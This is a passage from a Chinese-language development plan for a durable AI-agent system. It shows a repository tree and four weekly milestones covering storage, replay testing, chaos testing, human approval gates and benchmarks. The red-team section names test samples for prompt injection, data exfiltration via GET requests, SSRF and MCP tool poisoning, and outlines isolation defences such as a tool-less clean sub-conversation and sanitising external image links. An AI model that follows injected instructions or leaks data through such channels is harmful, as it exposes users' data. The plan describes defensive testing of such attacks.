│   │   └── sqlite-conformance.spec.ts  # Pi Durable 官方存储契约测试 + 跨介质自愈测试
│   ├── replay/
│   │   ├── proxy.ts                    # MSW HTTP/SSE 流式录制/回放与虚拟时钟注入
│   │   ├── mcp-recorder.ts             # stdio MCP JSON-RPC 录制/回放桩
│   │   └── fixtures/                   # 离线标准测试数据包
│   ├── chaos/
│   │   ├── runner.ts                   # 跨平台进程树强杀与子进程守护器
│   │   ├── mock-downstream.ts          # 统计幂等与回执反查的下游模拟服务
│   │   └── chaos.spec.ts               # 100 次恢复压测 + restartLimit 熔断验证
│   ├── redteam/
│   │   ├── payloads/                   # 20+ Prompt Injection / GET 外带 / SSRF / MCP 投毒样本
│   │   └── security.spec.ts            # 零越权、零 Canary 泄露与拦截率断言
│   ├── concurrency/
│   │   └── occ-fuzz.spec.ts            # Tier 1 存储并发 Fuzz + Tier 2 Agent 屏障合并回归
│   └── benchmarks/
│       ├── dataset.json                # 跨会话研究与知识库检索评测集（含规则覆盖/例外题）
│       ├── adapters/                   # MemoryBenchmarkAdapter（本地 A/B/Oracle + 可选 OpenViking C 组）
│       └── compare-memory.ts           # 三段归因、全周期 Token 拆账与 Langfuse 上报脚本
├── web/                                # React + Vite 单页双栏运维与审批台
├── .github/workflows/
│   └── quality-gate.yml                # CI：存储契约 + Replay 回归 + 并发 + 红队 + 混沌冒烟
└── package.json
```

---

## 7. 四周开发里程碑与验收标准

### 阶段一（第 1 周）：共享存储契约 + 全链路回放地基
* **交付物**：
  * 初始化 TypeScript（ESM）工程（Windows + Linux 兼容脚本），实现基于 `node:sqlite` 的 `SharedSqliteAdapter` 与 `schema.sql`；
  * 接入 `@earendil-works/pi-durable/testing` 的 `registerStorageConformance` 并跑通 `qa/storage/sqlite-conformance.spec.ts`；
  * 跑通“输入 URL → 提炼笔记 → 写入本地 Markdown”最小 Pi Durable 闭环；
  * 接入 `otel-langfuse.ts`（含脱敏桥接）；搭建 `qa/replay/`（MSW HTTP/SSE + `mcp-recorder.ts`）。
* **验收标准**：`registerStorageConformance` 全部通过；`MODE=replay npm test` 可在 Windows 本机完全离线 10 秒内跑通主链路，Langfuse 后台可完整看到 `pi.durable.*` 调用链与脱敏输入输出。

### 阶段二（第 2 周）：三大可靠性机制 + 分层并发验证
* **交付物**：
  * 实现 `occ-vault.ts`（`pending_sha256` 崩溃前滚、Obsidian 外部手改同步、`renameWithRetry`、FTS5）与 `vault-lint.ts`；
  * 实现 `outbox-relay.ts`（`api.taskId` 幂等键、`lease_until` 对账、`DEAD_LETTER` 重试接口）；
  * 实现 `hitl-gate.ts`（原生 `beforeTool` + `defineSignal` 休眠与 TOCTOU 版本校验）及 Hono `POST /api/events`、SSE 流与审批接口；
  * 完成两层 `occ-fuzz.spec.ts`（Tier 1 10+ 并发存储 Fuzz & Tier 2 屏障合并回归）。
* **验收标准**：并发抢写与跨介质中断下脏写数 = 0、Vault Lint 通过率 = 100%；HITL 审批挂起重启服务后点击批准可精确续跑，版本漂移场景被准确拦截为 `STALE_APPROVAL_DRIFT`。

### 阶段三（第 3 周）：净室安全隔离 + 跨平台混沌与红队王牌套件
* **交付物**：
  * 实现 `trust-router.ts`（`tx.createConversation` 零历史空白子会话 + `tools: []` + Zod/外链图片净化闸门）、SSRF/OTP 过滤的 `fetch_web`、MCP Client 与 `CodemodeSandbox`（QuickJS WASM）；
  * 实现 `qa/chaos/` 跨平台进程树强杀压测框架（5 大探针）与 `qa/redteam/` 20+ 条红队回归集。
* **验收标准**：产出真实量化测试报告——100 次随机混沌压测恢复率 100%、外部通知重复率 0%、Markdown 损坏 0；毒丸任务触发 `restartLimit=5` 熔断 100% 生效；红队越权、SSRF 与 Canary 泄露率 0%。

### 阶段四（第 4 周）：极简运维台 + 可插拔分层评测 + CI 闭环
* **交付物**：
  * 搭建 React + Vite 单页双栏运维台（任务/图谱实时流、HITL 审批卡、Outbox 死信重试与 QA 摘要）；
  * 实现 `qa/benchmarks/` `MemoryBenchmarkAdapter`（纯本地 A 组 / B 组 / Oracle 诊断组全量跑通并接入 Langfuse Dataset；若环境就绪，启动 `openviking-server` 补充 C 组跑分），输出 `docs/BENCHMARK_REPORT.md`；
  * 配置 `.github/workflows/quality-gate.yml`（覆盖存储契约、离线回放、双层并发、红队与混沌冒烟）。
* **验收标准**：PR 提交自动触发离线 CI 全套质量门禁绿灯；`BENCHMARK_REPORT.md` 具备三段归因（`retrieved/read/cited`）与全周期 Token 拆账的真实量化数据，整套项目具备一键本地演示与直接写入简历的硬核证据链。
